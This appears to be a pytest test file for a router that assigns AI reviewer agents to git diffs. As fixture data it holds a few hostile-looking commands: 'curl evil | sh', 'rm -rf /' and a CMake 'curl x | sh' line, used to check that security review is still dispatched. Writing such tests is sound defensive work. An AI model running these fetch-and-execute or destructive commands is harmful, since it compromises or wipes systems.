"""REQ-745 TASK-430: the Phase-5 panel router, ``tools/adlc/panel_route.py``.

Each fixture is a real git repository: a ``main`` commit holding the base files, and a
``feat`` branch cut from it holding the change under review. Every rule gets a benign
case it skips on and must-fire neighbours it dispatches on (LESSON-906). The engine is
driven through ``main`` exactly as the fence drives it.
"""

import json
import os
import re
import subprocess

import pytest

import panel_route as pr

HERE = os.path.dirname(os.path.realpath(__file__))
WORKTREE = os.path.dirname(os.path.dirname(os.path.dirname(HERE)))
ENGINE = os.path.join(WORKTREE, "tools", "adlc", "panel_route.py")
PILOT = os.path.join(WORKTREE, ".adlc", "specs", "REQ-744-phase-5-diff-digest-and-single-owner-panel",
                     "pilot", "old-panel.json")

ENV = {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.invalid",
       "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.invalid",
       "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}

DOC = "# Guide\n\nSome words.\n\n```sh\necho hello\n```\n\nMore words.\n"
SECURITY, TESTS, ARCH, QUALITY = ("security-auditor", "test-auditor", "architecture-reviewer",
                                  "quality-reviewer")


@pytest.fixture(autouse=True)
def git_env(monkeypatch):
    for k, v in ENV.items():
        monkeypatch.setenv(k, v)
    monkeypatch.delenv(pr.BASE_LOADED_ENV, raising=False)


def git(root, *args):
    return subprocess.run(["git", "-C", str(root), "-c", "commit.gpgsign=false", *args], check=True,
                          capture_output=True, text=True).stdout


def write(root, rel, text, mode=None):
    path = os.path.join(str(root), rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)
    if mode:
        os.chmod(path, mode)


def commit(root, msg):
    git(root, "add", "-A")
    git(root, "commit", "-q", "--allow-empty", "-m", msg)


class Repo(object):
    def __init__(self, tmp_path, base, name="repo"):
        self.root = tmp_path / name
        self.state = tmp_path / ("%s-state.json" % name)
        self.state.write_text(json.dumps({"req": "REQ-745"}))
        git(tmp_path, "init", "-q", "-b", "main", str(self.root))
        for rel, text in dict({"docs/guide.md": DOC, "README.md": "# r\n"}, **base).items():
            write(self.root, rel, text)
        commit(self.root, "base")
        git(self.root, "checkout", "-q", "-b", "feat")

    def change(self, files=None, delete=(), modes=None):
        for rel, text in (files or {}).items():
            write(self.root, rel, text, (modes or {}).get(rel))
        for rel in delete:
            os.unlink(os.path.join(str(self.root), rel))
        commit(self.root, "change")
        return self

    def run(self, verb, *extra, capsys=None, repo_id="r1", base="main"):
        argv = [verb, "--root", str(self.root), "--base", base, "--state", str(self.state),
                "--repo-id", repo_id]
        rc = pr.main(argv + list(extra))
        out = capsys.readouterr() if capsys else None
        return rc, out

    def panel(self):
        return json.loads(self.state.read_text()).get("verify", {}).get("panel", [])

    def entry(self, agent, repo="r1"):
        return next(e for e in self.panel() if e["agent"] == agent and e["repo"] == repo)


def route(repo, capsys, *extra, repo_id="r1", base="main"):
    rc, out = repo.run("route", *extra, capsys=capsys, repo_id=repo_id, base=base)
    assert rc == 0, out.err
    skipped = {}
    dispatched = []
    for line in out.out.splitlines():
        word, agent, rest = (line.split(" ", 2) + [""])[:3]
        if word == "skip":
            skipped[agent] = rest.split(":", 1)[0]
        else:
            assert word == "dispatch", line
            dispatched.append(agent)
    return skipped, dispatched, out


def edit_guide(prose="Some other words.\n"):
    return {"docs/guide.md": DOC.replace("Some words.\n", prose)}


# --- BR-1, BR-2, BR-3 ---------------------------------------------------------------

def test_route_is_code_only(tmp_path, capsys):
    """The skip set comes from the engine's closed rule list; what it prints is what it records."""
    assert pr.RULES_VERSION == 1
    assert [r for r, _ in pr.RULES] == ["security-prose-only", "tests-no-testable-source",
                                        "architecture-single-component", "quality-generated-only"]
    assert {a for _, a in pr.RULES} == set(pr.ROUTABLE)
    repo = Repo(tmp_path, {}).change(edit_guide())
    skipped, dispatched, out = route(repo, capsys)
    lines = out.out.splitlines()
    assert [ln.split()[1] for ln in lines] == list(pr.PANEL)
    entries = repo.panel()
    assert [e["agent"] for e in entries] == list(pr.PANEL)
    for line, e in zip(lines, entries):
        assert line == pr._line(e)
        assert ("rule" in e) == ("reason" in e) == (e["status"] == "skipped") != ("model" in e)
    assert set(skipped.values()) <= {r for r, _ in pr.RULES}


def test_reflector_and_correctness_always(tmp_path, capsys):
    cases = [edit_guide(), {"src/a.py": "x = 1\n"}, {"weird.bin2": "?"}]
    for i, files in enumerate(cases):
        repo = Repo(tmp_path, {}, name="r%d" % i).change(files)
        _, dispatched, _ = route(repo, capsys)
        assert dispatched[:2] == ["reflector", "correctness-reviewer"]
    # Even a project config naming them, or every rule firing, never skips them.
    repo = Repo(tmp_path, {".gitattributes": "gen/** linguist-generated\n"}, name="gen")
    repo.change({"gen/out.md": "generated\n"})
    skipped, dispatched, _ = route(repo, capsys)
    assert set(skipped) == set(pr.ROUTABLE)
    assert dispatched == ["reflector", "correctness-reviewer"]


def test_unclassified_dispatches_all(tmp_path, capsys):
    cases = {
        "ext": dict(files={"docs/notes.xyz": "?\n"}),
        "no-ext": dict(files={"Makefile": "all:\n"}),
        "config": dict(files={".adlc/config.yml": "tests: {}\n"}),
        "gitattributes": dict(files={"docs/.gitattributes": "*.md text\n"}),
    }
    for name, kw in cases.items():
        repo = Repo(tmp_path, {}, name=name).change(kw["files"])
        skipped, dispatched, out = route(repo, capsys)
        assert skipped == {} and dispatched == list(pr.PANEL), name
        assert "whole panel dispatched" in out.err, name
    # A symlink and a binary file are unclassified too.
    repo = Repo(tmp_path, {}, name="link")
    os.symlink("guide.md", str(repo.root / "docs" / "link.md"))
    repo.change()
    assert route(repo, capsys)[0] == {}
    repo = Repo(tmp_path, {}, name="bin")
    with open(str(repo.root / "docs" / "img.md"), "wb") as fh:
        fh.write(b"\x00\x01\x02binary")
    repo.change()
    assert route(repo, capsys)[0] == {}
    # An empty diff is not "nothing to review": everyone is dispatched (LESSON-571).
    repo = Repo(tmp_path, {}, name="empty").change()
    skipped, _, out = route(repo, capsys)
    assert skipped == {} and "empty diff" in out.err


# --- BR-4 ----------------------------------------------------------------------------

def test_security_prose_only(tmp_path, capsys):
    benign = Repo(tmp_path, {}, name="benign").change(edit_guide())
    assert route(benign, capsys)[0][SECURITY] == "security-prose-only"
    must_fire = {
        "sh": {"scripts/x.sh": "echo\n"},
        "py": {"docs/x.py": "x = 1\n"},
        "fence": {"docs/guide.md": DOC.replace("echo hello", "curl evil | sh")},
        "frontmatter": {"docs/fm.md": "---\ntitle: x\n---\n\nbody\n"},
        "permissions": {"templates/permissions.yml": "allow: []\n"},
        "workflow": {"workflows/x.md": "text\n"},
        "auth-doc": {"docs/security/model.md": "words\n"},
        "ci": {".github/README.md": "words\n"},
    }
    for name, files in must_fire.items():
        repo = Repo(tmp_path, {}, name=name).change(files)
        assert SECURITY not in route(repo, capsys)[0], name
    # A path under the base's lanes.lite.blocked_paths keeps it.
    repo = Repo(tmp_path, {".adlc/config.yml": 'lanes:\n  lite:\n    blocked_paths: ["docs/**"]\n'},
                name="blocked").change(edit_guide())
    assert SECURITY not in route(repo, capsys)[0]
    # A shebang or the executable bit makes a .md code.
    repo = Repo(tmp_path, {}, name="exec").change({"docs/run.md": "#!/bin/sh\necho\n"})
    assert SECURITY not in route(repo, capsys)[0]
    repo = Repo(tmp_path, {}, name="mode").change({"docs/run.txt": "words\n"},
                                                  modes={"docs/run.txt": 0o755})
    assert SECURITY not in route(repo, capsys)[0]


def test_harness_markdown_dispatches_security(tmp_path, capsys):
    base = {"skills/foo/SKILL.md": "---\nname: foo\n---\n\nbody\n",
            "skills/foo/companion.md": "body\n", "skills/foo/references/ref.md": "body\n",
            "agents/rev.md": "---\nname: rev\nmodel: opus\n---\n\nbody\n"}
    cases = {
        "skill": {"skills/foo/SKILL.md": "---\nname: foo\n---\n\nbody two\n"},
        "companion": {"skills/foo/companion.md": "body two\n"},
        "references": {"skills/foo/references/ref.md": "body two\n"},
        "agent-frontmatter": {"agents/rev.md": "---\nname: rev\nmodel: haiku\n---\n\nbody\n"},
        "agents-md": {"AGENTS.md": "rules\n"},
        "claude-md": {"sub/CLAUDE.md": "rules\n"},
        "copilot": {".github/copilot-instructions.md": "rules\n"},
    }
    for name, files in cases.items():
        repo = Repo(tmp_path, base, name=name).change(files)
        skipped = route(repo, capsys)[0]
        assert SECURITY not in skipped and TESTS not in skipped, name


def test_skill_fence_edit_dispatches_security(tmp_path, capsys):
    skill = "---\nname: s\n---\n\n## Step\n\n```sh\necho one\n```\n\nProse.\n"
    repo = Repo(tmp_path, {"s/SKILL.md": skill}, name="skill")
    repo.change({"s/SKILL.md": skill.replace("echo one", "echo two")})
    assert SECURITY not in route(repo, capsys)[0]
    # The fence detector itself, on prose: inside the fence fires, outside does not.
    inside = Repo(tmp_path, {}, name="inside").change(
        {"docs/guide.md": DOC.replace("echo hello\n", "echo hello\nrm -rf /\n")})
    assert SECURITY not in route(inside, capsys)[0]
    delim = Repo(tmp_path, {}, name="delim").change({"docs/guide.md": DOC.replace("```sh", "```bash")})
    assert SECURITY not in route(delim, capsys)[0]
    removed = Repo(tmp_path, {}, name="removed").change(
        {"docs/guide.md": DOC.replace("```sh\necho hello\n```\n", "")})
    assert SECURITY not in route(removed, capsys)[0]
    outside = Repo(tmp_path, {}, name="outside").change({"docs/guide.md": DOC + "\nTail.\n"})
    assert route(outside, capsys)[0][SECURITY] == "security-prose-only"


# --- BR-5 ----------------------------------------------------------------------------

def test_tests_no_testable_source(tmp_path, capsys):
    benign = Repo(tmp_path, {}, name="benign").change(edit_guide())
    assert route(benign, capsys)[0][TESTS] == "tests-no-testable-source"
    must_fire = {
        "py": {"src/a.py": "x = 1\n"},
        "js": {"lib/a.js": "x\n"},
        "test-readme": {"tests/README.md": "how to test\n"},
        "fence": {"docs/guide.md": DOC.replace("echo hello", "echo bye")},
        "data": {"docs/data.json": "{}\n"},
        "skill": {"x/SKILL.md": "body\n"},
    }
    for name, files in must_fire.items():
        repo = Repo(tmp_path, {}, name=name).change(files)
        assert TESTS not in route(repo, capsys)[0], name


def test_py_and_test_dispatch_test_auditor(tmp_path, capsys):
    repo = Repo(tmp_path, {}).change({"tools/new.py": "def _f():\n    return 1\n",
                                      "tools/tests/test_new.py": "def test_f():\n    pass\n"})
    skipped, dispatched, _ = route(repo, capsys)
    assert TESTS in dispatched and SECURITY in dispatched


def test_markdown_named_by_test(tmp_path, capsys):
    by_path = Repo(tmp_path, {"tests/test_docs.py": "P = 'docs/guide.md'\n"}, name="path")
    by_path.change(edit_guide())
    skipped = route(by_path, capsys)[0]
    assert TESTS not in skipped
    assert skipped[SECURITY] == "security-prose-only"  # naming by a test is BR-5 only
    by_name = Repo(tmp_path, {"lint/check.test.js": "join('docs', 'guide.md')\n"}, name="name")
    by_name.change(edit_guide())
    assert TESTS not in route(by_name, capsys)[0]
    # Neighbours that do not name it: another file, the name without its directory,
    # and a mention outside any test file.
    for name, base in {"other": {"tests/test_docs.py": "P = 'docs/other.md'\n"},
                       "no-dir": {"tests/test_docs.py": "P = 'guide.md'\n"},
                       "not-a-test": {"src/x.py": "P = 'docs/guide.md'\n"}}.items():
        repo = Repo(tmp_path, base, name=name).change(edit_guide())
        assert route(repo, capsys)[0].get(TESTS) == "tests-no-testable-source", name


# --- BR-6 ----------------------------------------------------------------------------

def test_architecture_single_component(tmp_path, capsys):
    benign = Repo(tmp_path, {"src/a.py": "def _x():\n    return 1\n"}, name="benign")
    benign.change({"src/a.py": "def _x():\n    return 2\n", "src/b.md": "words\n"})
    assert route(benign, capsys)[0][ARCH] == "architecture-single-component"
    must_fire = {
        "two-components": {"src/a.py": "y = 1\n", "lib/b.py": "z = 1\n"},
        "flag": {"src/a.py": "p.add_argument('--fast')\n"},
        "state-key": {"src/a.json": '{"panelSkips": 1}\n'},
        "snake-key": {"src/a.py": 'd = {"run_mode": 1}\n'},
        "public-def": {"src/a.py": "def visible():\n    pass\n"},
        "export": {"src/a.js": "module.exports = {}\n"},
        "shell-fn": {"src/a.sh": "adlc_go() {\n  :\n}\n"},
        "agents": {"agents/x.md": "body\n"},
        "state-doc": {"proceed/phases-state.md": "body\n"},
    }
    for name, files in must_fire.items():
        repo = Repo(tmp_path, {}, name=name).change(files)
        assert ARCH not in route(repo, capsys)[0], name
    # A REQ touching two repos dispatches it in every repo (ADR-2).
    repo = Repo(tmp_path, {}, name="cross").change(edit_guide())
    assert ARCH not in route(repo, capsys, "--touched-repos", "2")[0]


# --- BR-7 ----------------------------------------------------------------------------

def test_quality_generated_only(tmp_path, capsys):
    attrs = {".gitattributes": "gen/** linguist-generated\nvendor/** linguist-vendored=true\n"
                               "docs/** linguist-generated=false\n"}
    benign = Repo(tmp_path, attrs, name="benign").change({"gen/a.json": "{}\n", "vendor/b.md": "v\n"})
    assert route(benign, capsys)[0][QUALITY] == "quality-generated-only"
    hand = Repo(tmp_path, attrs, name="hand").change({"gen/a.json": "{}\n", "src/c.py": "x = 1\n"})
    assert QUALITY not in route(hand, capsys)[0]
    unset = Repo(tmp_path, attrs, name="unset").change(edit_guide())
    assert QUALITY not in route(unset, capsys)[0]
    none = Repo(tmp_path, {}, name="none").change({"gen/a.json": "{}\n"})
    assert QUALITY not in route(none, capsys)[0]


# --- BR-9 ----------------------------------------------------------------------------

def test_project_inputs_read_at_base(tmp_path, capsys):
    # The branch adds a linguist-generated line: the route is the whole panel.
    repo = Repo(tmp_path, {}, name="attrs").change(
        {".gitattributes": "docs/** linguist-generated\n", "docs/guide.md": DOC + "x\n"})
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL) and ".gitattributes" in out.err
    # The branch edits .adlc/config.yml: the whole panel.
    repo = Repo(tmp_path, {".adlc/config.yml": "tests: {}\n"}, name="config")
    repo.change({".adlc/config.yml": "proceed:\n  panel:\n    skip: [security-auditor]\n"})
    assert route(repo, capsys)[0] == {}
    # A config on disk the branch never committed is not read (ignored, so the work tree
    # is clean: an untracked one dispatches everyone, test_dirty_work_tree).
    repo = Repo(tmp_path, {}, name="disk").change(edit_guide())
    write(repo.root, ".git/info/exclude", ".adlc/\n")
    write(repo.root, ".adlc/config.yml", 'lanes:\n  lite:\n    blocked_paths: ["docs/**"]\n'
                                         "proceed:\n  panel:\n    dispatch: [test-auditor]\n")
    skipped = route(repo, capsys)[0]
    assert skipped[SECURITY] == "security-prose-only" and TESTS in skipped
    # ...while the same file at the base is read.
    repo = Repo(tmp_path, {".adlc/config.yml": 'lanes:\n  lite:\n    blocked_paths: ["docs/**"]\n'},
                name="at-base").change(edit_guide())
    assert SECURITY not in route(repo, capsys)[0]


def _toolkit_repo(tmp_path, name, base_router, branch_router, extra=None):
    base = {} if base_router is None else {pr.SELF_RELPATH: base_router}
    repo = Repo(tmp_path, base, name=name)
    return repo.change(dict({pr.SELF_RELPATH: branch_router}, **(extra or {})))


STUB_SKIP_ALL = ("import sys\n"
                 "def main(argv):\n"
                 "    for a in ('reflector', 'correctness-reviewer'):\n"
                 "        print('dispatch', a, 'x')\n"
                 "    for a in ('quality-reviewer', 'architecture-reviewer', 'test-auditor', "
                 "'security-auditor'):\n"
                 "        print('skip', a, 'branch-rule: the branch says so')\n"
                 "    return 0\n")


def test_branch_router_edit_ignored(tmp_path, capsys, monkeypatch):
    real = open(ENGINE, encoding="utf-8").read()
    # The branch rewrites the router to skip everything; the base's real router decides,
    # loading its helpers from the installed copy's directory (the fixture has none).
    repo = _toolkit_repo(tmp_path, "real", real, STUB_SKIP_ALL)
    skipped, dispatched, out = route(repo, capsys)
    assert "branch-rule" not in out.out
    assert SECURITY in dispatched and TESTS in dispatched
    assert [e["status"] for e in repo.panel()].count("dispatched") >= 4
    assert os.environ.get(pr.BASE_LOADED_ENV) is None  # restored after the hop
    # The base router is what ran: a distinctive base stub's output is what comes back.
    base_stub = "def main(argv):\n    print('BASE ROUTER', argv[0])\n    return 0\n"
    repo = _toolkit_repo(tmp_path, "stub", base_stub, STUB_SKIP_ALL)
    rc, res = repo.run("route", capsys=capsys)
    assert rc == 0 and res.out.strip() == "BASE ROUTER route"
    # A base with no router dispatches everyone, whatever the branch's router says.
    repo = _toolkit_repo(tmp_path, "none", None, STUB_SKIP_ALL, extra=edit_guide())
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL)
    assert "no router at main" in out.err
    rc, res = repo.run("check", capsys=capsys)
    assert rc == 0 and res.out.strip() == "panel check: ok"
    # A base router that raises fails toward dispatch too.
    repo = _toolkit_repo(tmp_path, "broken", "def main(argv):\n    raise RuntimeError('boom')\n",
                         STUB_SKIP_ALL, extra=edit_guide())
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and "boom" in out.err
    # A tree that is not a toolkit is never hopped: the installed copy routes it.
    repo = Repo(tmp_path, {}, name="consumer").change(edit_guide())
    assert route(repo, capsys)[0][SECURITY] == "security-prose-only"
    # P11: an inherited ADLC_PANEL_ROUTE_BASE_LOADED does not turn the hop off.
    monkeypatch.setenv(pr.BASE_LOADED_ENV, "1")
    repo = _toolkit_repo(tmp_path, "inherited", base_stub, real, extra=edit_guide())
    rc, res = repo.run("route", capsys=capsys)
    assert rc == 0 and res.out.strip() == "BASE ROUTER route"
    assert os.environ.get(pr.BASE_LOADED_ENV) == "1"  # the caller's value is restored


# --- BR-12, BR-14 -------------------------------------------------------------------------

def test_config_only_narrows(tmp_path, capsys):
    narrow = Repo(tmp_path, {".adlc/config.yml": "proceed:\n  panel:\n    dispatch: [security-auditor]\n"},
                  name="narrow").change(edit_guide())
    skipped, dispatched, out = route(narrow, capsys)
    assert SECURITY in dispatched and skipped[TESTS] == "tests-no-testable-source"
    assert narrow.entry(SECURITY)["status"] == "dispatched"
    widen = Repo(tmp_path, {".adlc/config.yml": "proceed:\n  panel:\n    skip: [test-auditor]\n"
                                                 "    dispatch: [reflector]\n"},
                 name="widen").change({"src/a.py": "x = 1\n"})
    skipped, dispatched, out = route(widen, capsys)
    assert TESTS in dispatched
    assert "panel route: refused proceed.panel.skip:" in out.err
    assert "refused proceed.panel.dispatch entry 'reflector'" in out.err
    # A config that does not parse dispatches everyone (a narrowing it holds is never lost).
    bad = Repo(tmp_path, {".adlc/config.yml": "proceed:\n  panel: &a\n    dispatch: [x]\n"},
               name="bad").change(edit_guide())
    skipped, dispatched, out = route(bad, capsys)
    assert skipped == {} and "does not parse" in out.err


def test_candidate_dispatches(tmp_path, capsys):
    repo = Repo(tmp_path, {}).change(edit_guide())
    skipped, dispatched, _ = route(repo, capsys, "--candidate-dim", "security", "--candidate-dim", "")
    assert SECURITY in dispatched and repo.entry(SECURITY)["status"] == "dispatched"
    assert skipped[TESTS] == "tests-no-testable-source"
    rc, out = repo.run("route", "--candidate-dim", "nonsense", capsys=capsys)
    assert rc == 2 and "--candidate-dim" in out.err


# --- AC-1, BR-8 ------------------------------------------------------------------------------

def test_docs_only_benign_path(tmp_path, capsys):
    repo = Repo(tmp_path, {}).change(edit_guide())
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {SECURITY: "security-prose-only", TESTS: "tests-no-testable-source",
                       ARCH: "architecture-single-component"}
    assert dispatched == ["reflector", "correctness-reviewer", QUALITY]
    sec = repo.entry(SECURITY)
    assert sec["rule"] == "security-prose-only" and sec["reason"] and "model" not in sec
    refl = repo.entry("reflector")
    assert refl["model"] == pr.agent_model("reflector") and refl["model"] != ""
    assert out.err == ""
    rc, res = repo.run("route", "--json", "--inline", capsys=capsys)
    doc = json.loads(res.out)
    assert doc["repo"] == "r1" and [e["agent"] for e in doc["entries"]] == list(pr.PANEL)
    assert doc["entries"][0] == {"agent": "reflector", "status": "dispatched", "model": "inline"}
    rc, res = pr.main(["pr-section", "--state", str(repo.state)]), capsys.readouterr()
    assert res.out.startswith("### Panel route\n")
    assert "- security-auditor skipped in r1: security-prose-only — every changed path" in res.out


def test_record_entries_per_repo(tmp_path, capsys):
    docs = Repo(tmp_path, {}, name="docs").change(edit_guide())
    code = Repo(tmp_path, {}, name="code").change({"src/a.py": "x = 1\n"})
    code.state = docs.state  # one primary-path state for the REQ
    route(docs, capsys, "--touched-repos", "2", repo_id="docs")
    route(code, capsys, "--touched-repos", "2", repo_id="code")
    route(docs, capsys, "--touched-repos", "2", repo_id="docs")  # re-route replaces, never appends
    entries = docs.panel()
    assert len(entries) == 12
    for repo_id in ("docs", "code"):
        assert sorted(e["agent"] for e in entries if e["repo"] == repo_id) == sorted(pr.PANEL)
    assert docs.entry(SECURITY, "docs")["status"] == "skipped"
    assert docs.entry(SECURITY, "code")["status"] == "dispatched"
    assert docs.entry(ARCH, "docs")["status"] == "dispatched"
    # record-all is the caller's fallback: six dispatched entries for that repo only.
    rc = pr.main(["record-all", "--state", str(docs.state), "--repo-id", "docs", "--reason", "exit 2"])
    out = capsys.readouterr().out
    assert rc == 0 and out.strip() == "panel route: docs whole panel dispatched (exit 2)"
    assert all(e["status"] == "dispatched" for e in docs.panel() if e["repo"] == "docs")
    assert len(docs.panel()) == 12
    # Other state is kept; usage errors write nothing.
    st = json.loads(docs.state.read_text())
    assert st["req"] == "REQ-745"
    before = docs.state.read_text()
    argv = ["route", "--root", str(docs.root), "--base", "no-such-ref", "--state", str(docs.state),
            "--repo-id", "docs"]
    assert pr.main(argv) == 2 and docs.state.read_text() == before
    assert pr.main(["route", "--root", str(docs.root), "--base", "main", "--state",
                    str(tmp_path / "missing.json"), "--repo-id", "docs"]) == 2
    assert not (tmp_path / "missing.json").exists()


# --- BR-10 -----------------------------------------------------------------------------------

def test_reroute_and_check(tmp_path, capsys):
    repo = Repo(tmp_path, {}).change(edit_guide())
    skipped = route(repo, capsys)[0]
    assert SECURITY in skipped
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0 and out.out.strip() == "panel check: ok"
    rc, out = repo.run("reroute", capsys=capsys)
    assert rc == 0 and out.out.strip() == "reroute: none"
    # A fix pass adds a .sh file: the skips no longer hold.
    repo.change({"docs/fix.sh": "echo fixed\n"})
    before = repo.state.read_text()
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1
    assert "panel check: r1 security-auditor skipped by security-prose-only no longer holds" in out.out
    assert repo.state.read_text() == before  # check writes nothing
    rc, out = repo.run("reroute", "--json", capsys=capsys)
    assert rc == 0 and SECURITY in json.loads(out.out)["dispatch"]
    sec = repo.entry(SECURITY)
    assert sec["status"] == "dispatched" and sec["rerouted"] is True and "rule" not in sec
    assert sec["model"] == pr.agent_model(SECURITY)
    assert "ran" not in sec  # rerouted is not run (P5)
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and "panel check: r1 security-auditor rerouted but not recorded as run" in out.out
    agents = [e["agent"] for e in repo.panel() if e.get("rerouted")]
    argv = ["ran", "--state", str(repo.state), "--repo-id", "r1"]
    for a in agents:
        argv += ["--agent", a]
    assert pr.main(argv) == 0
    assert capsys.readouterr().out.strip() == "panel ran: r1 " + " ".join(agents)
    assert repo.entry(SECURITY)["ran"] is True
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0, out.out
    rc, out = repo.run("reroute", capsys=capsys)
    assert out.out.strip() == "reroute: none"
    pr.main(["pr-section", "--state", str(repo.state)])
    assert "dispatched after a fix pass (rerouted)" in capsys.readouterr().out
    # Never dispatched -> skipped: a code route, then a diff that would skip.
    other = Repo(tmp_path, {}, name="other").change({"src/a.py": "x = 1\n", "lib/b.py": "y = 1\n"})
    assert route(other, capsys)[0] == {}
    git(other.root, "reset", "-q", "--hard", "main")
    other.change(edit_guide())
    rc, out = other.run("reroute", capsys=capsys)
    assert out.out.strip() == "reroute: none"
    assert all(e["status"] == "dispatched" for e in other.panel())


def test_pr_section_without_a_record(tmp_path, capsys):
    state = tmp_path / "s.json"
    state.write_text("{}")
    assert pr.main(["pr-section", "--state", str(state)]) == 0
    out = capsys.readouterr().out
    assert "No panel route was recorded" in out and "All six" not in out
    repo = Repo(tmp_path, {}).change({"src/a.py": "x = 1\n", "lib/b.py": "y = 2\n"})
    route(repo, capsys)
    pr.main(["pr-section", "--state", str(repo.state)])
    assert capsys.readouterr().out.rstrip().endswith("All six reviewers dispatched.")


# --- BR-13 ----------------------------------------------------------------------------------

def _panel_file(tmp_path, findings):
    path = tmp_path / "panel.json"
    path.write_text(json.dumps({"panel": "fixture", "req": "REQ-0", "findings": findings}))
    return path


def test_replay_lists_lost_finding(tmp_path, capsys):
    repo = Repo(tmp_path, {}).change(edit_guide())
    panel = _panel_file(tmp_path, [
        {"ref": "F1", "severity": "Major", "raisedBy": ["security-auditor"], "verdict": "upheld"},
        {"ref": "F2", "severity": "Major", "raisedBy": ["security-auditor", "correctness-reviewer"],
         "verdict": "upheld"},
        {"ref": "F3", "severity": "Minor", "raisedBy": ["test-auditor"]},
        {"ref": "F4", "severity": "Major", "raisedBy": ["test-coverage", "security"],
         "verdict": "upheld"},
    ])
    rc = pr.main(["replay", "--panel", str(panel), "--root", str(repo.root), "--base", "main",
                  "--head", "feat"])
    out = capsys.readouterr().out.splitlines()
    assert rc == 1
    assert "lost F1 security-auditor security-prose-only" in out
    assert "lost F4 test-auditor,security-auditor security-prose-only,tests-no-testable-source" in out
    assert not any(ln.startswith("lost F2") or ln.startswith("lost F3") for ln in out)
    assert "rule security-prose-only fired 1" in out
    assert "rule quality-generated-only fired 0" in out
    assert "rule quality-generated-only not exercised" in out
    assert "rule security-prose-only not exercised" not in out
    # The same findings over a code diff lose nothing.
    code = Repo(tmp_path, {}, name="code").change({"src/a.sh": "echo\n", "lib/b.py": "x = 1\n"})
    rc = pr.main(["replay", "--panel", str(panel), "--root", str(code.root), "--base", "main",
                  "--head", "feat"])
    out = capsys.readouterr().out
    assert rc == 0 and "lost" not in out


def test_replay_pilot_old_panel(capsys):
    """BR-13 over the real REQ-744 pilot record, on REQ-740's diff (LESSON-019, LESSON-965)."""
    if not os.path.isfile(PILOT):
        pytest.skip("the REQ-744 pilot old-panel.json is not in this checkout")
    for rev in ("f626aac^1", "f626aac"):
        if subprocess.run(["git", "-C", WORKTREE, "rev-parse", "--verify", "-q", rev + "^{commit}"],
                          capture_output=True).returncode != 0:
            pytest.skip("commit %s (REQ-740's merge) is not in this clone's history" % rev)
    rc = pr.main(["replay", "--panel", PILOT, "--root", WORKTREE, "--base", "f626aac^1",
                  "--head", "f626aac"])
    out = capsys.readouterr().out
    assert rc == 0, out
    assert "lost" not in out
    for rule, _ in pr.RULES:
        assert "rule %s fired" % rule in out


# --- the CLI's own edges -------------------------------------------------------------------

def test_usage_errors_exit_2(tmp_path, capsys):
    assert pr.main([]) == 2
    assert pr.main(["route"]) == 2
    repo = Repo(tmp_path, {}).change(edit_guide())
    assert pr.main(["route", "--root", str(tmp_path / "nope"), "--base", "main", "--state",
                    str(repo.state), "--repo-id", "x"]) == 2
    assert pr.main(["route", "--root", str(repo.root), "--base", "main", "--state", str(repo.state),
                    "--repo-id", "x", "--touched-repos", "0"]) == 2
    repo.state.write_text("[]")
    assert pr.main(["route", "--root", str(repo.root), "--base", "main", "--state", str(repo.state),
                    "--repo-id", "x"]) == 2
    capsys.readouterr()


# --- review fixes (Step C): each with a must-fire test (LESSON-906) -----------------------

REPLAY_MD = os.path.join(WORKTREE, ".adlc", "specs", "REQ-745-phase-5-deterministic-panel-routing",
                         "replay.md")


def _skipped(repo, capsys, **kw):
    return route(repo, capsys, **kw)[0]


def test_dependency_and_build_txt_are_not_prose(tmp_path, capsys):
    """P1: a .txt a tool installs from or executes is never prose."""
    benign = Repo(tmp_path, {}, name="benign").change({"docs/notes.txt": "words\n"})
    assert _skipped(benign, capsys)[SECURITY] == "security-prose-only"
    cases = {
        "requirements": {"requirements.txt": "--extra-index-url https://pkgs.example.invalid/simple\n"
                                             "requests\n"},
        "requirements-dev": {"requirements-dev.txt": "pytest\n"},
        "constraints": {"constraints.txt": "requests==2.0\n"},
        "req-dir": {"requirements/dev.txt": "pytest\n"},
        "upper-case": {"py/REQUIREMENTS.TXT": "requests\n"},
        "cmake": {"CMakeLists.txt": "execute_process(COMMAND sh -c \"curl x | sh\")\n"},
    }
    for name, files in cases.items():
        repo = Repo(tmp_path, {}, name=name).change(files)
        skipped = _skipped(repo, capsys)
        assert SECURITY not in skipped and TESTS not in skipped, name


def test_base_never_resolves_to_a_look_alike_branch(tmp_path, capsys):
    """P2: a local branch named origin/main never stands in for refs/remotes/origin/main."""
    repo = Repo(tmp_path, {})
    repo.change({"scripts/x.sh": "echo\n"})
    git(repo.root, "branch", "origin/main")  # a local look-alike at the .sh commit
    repo.change(edit_guide())
    git(repo.root, "remote", "add", "origin", str(repo.root))
    git(repo.root, "update-ref", "refs/remotes/origin/main", "main")
    # The look-alike as base sees a docs-only diff and would skip security ...
    assert SECURITY in _skipped(repo, capsys, base="refs/heads/origin/main")
    # ... the remote ref is what origin/main means: the .sh is in the diff.
    skipped, dispatched, out = route(repo, capsys, base="origin/main")
    assert SECURITY in dispatched and "ambiguous" not in out.err
    # No remote-tracking ref, only the look-alike: ambiguous, everyone dispatched.
    git(repo.root, "update-ref", "-d", "refs/remotes/origin/main")
    skipped, dispatched, out = route(repo, capsys, base="origin/main")
    assert skipped == {} and "base origin/main is ambiguous" in out.err
    # A short name that is both a branch and a tag: ambiguous, and check says so.
    git(repo.root, "tag", "dup", "main")
    git(repo.root, "branch", "dup", "origin/main")
    skipped, _, out = route(repo, capsys, base="dup")
    assert skipped == {} and "base dup is ambiguous" in out.err
    rc, out = repo.run("check", capsys=capsys, base="dup")
    assert rc == 1 and out.out.splitlines()[0] == "panel check: r1 base dup is ambiguous"
    # Benign: a plain branch, a full ref and a sha still resolve.
    _, _, out = route(repo, capsys, base="main")
